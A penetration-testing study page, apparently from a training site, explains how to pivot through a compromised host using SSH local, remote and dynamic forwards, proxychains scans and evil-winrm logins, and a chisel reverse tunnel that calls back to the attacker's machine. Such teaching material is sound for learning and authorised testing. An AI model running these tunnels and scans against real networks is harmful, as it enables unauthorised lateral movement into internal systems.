---
title: Pivoting & tunnelling
parent: Concepts
---

# Pivoting & tunnelling
{: .no_toc }

How to reach machines you can't route to directly — by turning a compromised host into your doorway into the network behind it.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

## The problem

You've rooted one box. Scanning it, you find it has a *second* network interface onto `10.10.20.0/24` — a subnet your attacking machine can't even ping. Those internal hosts are often the real targets (a domain controller, a database), and they're only reachable *through* the box you already own.

```
  You (Kali)          Foothold box            Internal network
  192.168.x.x  ──────  192.168.x.50     ──────  10.10.20.0/24
                       10.10.20.5                (DC, DB, …)
                       ▲ dual-homed              ▲ you can't route here directly
```

**Pivoting** is using the foothold as a relay to reach that hidden subnet. **Tunnelling** is the mechanism: wrapping your traffic so it travels through the foothold's existing connection.

## Port forwarding — reach one service

If you only need *one* internal port (say a database on `10.10.20.10:3306`), forward it.

**SSH local forward** — bring a remote port to your own localhost:

```bash
# traffic to my 127.0.0.1:3306 comes out of the foothold, onto the internal host
ssh -L 3306:10.10.20.10:3306 user@192.168.x.50
mysql -h 127.0.0.1 -P 3306 -u root -p     # now reaches the internal DB
```

**SSH remote forward** — the reverse, for when the foothold can't reach *you* directly but you can reach it: it pushes an internal port back to your machine.

```bash
ssh -R 8080:10.10.20.10:80 user@kali
```

## SOCKS proxy — reach the whole subnet

Forwarding one port at a time is tedious. A **dynamic (SOCKS) proxy** turns the foothold into a general-purpose gateway: point any proxy-aware tool at it and reach *anything* on the far side.

```bash
ssh -D 1080 user@192.168.x.50        # opens a SOCKS proxy on my 127.0.0.1:1080
```

Then route tools through it with **proxychains** (edit `/etc/proxychains4.conf` → `socks5 127.0.0.1 1080`):

```bash
proxychains nmap -sT -Pn 10.10.20.0/24
proxychains evil-winrm -i 10.10.20.10 -u admin -p pass
```

{: .tip }
> Through a proxy, use **TCP connect** scans (`nmap -sT -Pn`) — SYN scans and ping don't survive a SOCKS tunnel. Expect it to be slow; scan narrow.

## chisel — when there's no SSH

Most Windows targets (and many stripped Linux ones) don't give you SSH. **chisel** builds the same SOCKS tunnel over HTTP, as a single portable binary.

```bash
# On Kali (the server, waiting for the foothold to call back)
./chisel server -p 8000 --reverse

# On the foothold (the client dials home and exposes a SOCKS proxy)
./chisel client 192.168.x.x:8000 R:socks
```

That gives you a SOCKS proxy on Kali's `127.0.0.1:1080` — feed it to proxychains exactly as above. **ligolo-ng** is a newer alternative that presents the remote network as a normal interface, so tools work without proxychains.

## The mental model

- **One port, you can SSH** → local/remote forward (`-L` / `-R`).
- **Whole subnet, you can SSH** → dynamic proxy (`-D`) + proxychains.
- **No SSH** → chisel or ligolo-ng, then proxychains.

Each new pivot can host *another* pivot: chain them to tunnel two or three networks deep. The command set stays the same — only the next hop changes.

→ Copy-paste commands: [Cheatsheet → Pivoting](../cheatsheet#pivoting--port-forwarding)
